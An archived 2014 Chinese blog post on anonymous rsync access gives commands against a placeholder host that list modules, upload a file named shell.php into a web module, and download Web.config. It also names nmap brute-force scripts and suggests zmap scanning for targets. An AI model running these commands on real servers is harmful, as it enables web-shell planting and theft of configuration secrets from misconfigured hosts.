---
title: rsync 匿名访问
author: Chu
blog_name: Chu's BLoG
blog_url: https://sh3ll.me/
source_url: https://sh3ll.me/posts/rsync-anonymous-access
published_at: '2014-06-26'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- Chu
- 网络安全
- 编程开发
summary: Chu 的博客
license: 版权归原作者所有
content_hash: sha256:22c0d6e36f91b9d8a0da5b5544a87fdeda7ad69123d90543ca44bc38e6376aa9
---

> **原文标题**：rsync 匿名访问
> **作者 / 博客**：Chu（[Chu's BLoG](https://sh3ll.me/)）
> **原文链接**：<https://sh3ll.me/posts/rsync-anonymous-access>
> **发布日期**：2014-06-26 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

发布时间: 2014-06-26 21:16
更新时间: 2014-06-26 21:16

最近看 wooyun hot bugs，关注到这个问题，感觉引起的危害还是比较大的，而且很多管理员也没有注意到。

基本语句：

```shell
rsync X.X.X.X::                                             //列模块
rsync /tmp/shell.php X.X.X.X::web/                          //写文件
rsync -avz X.X.X.X::web/Web.config /tmp/Web.config          //下载文件
```

有用的脚本：

- /usr/local/share/nmap/scripts/rsync-brute.nse //暴力破解密码
- /usr/local/share/nmap/scripts/rsync-list-modules.nse //列模块

实例就不来了，zmap 扫描下端口，很多的。
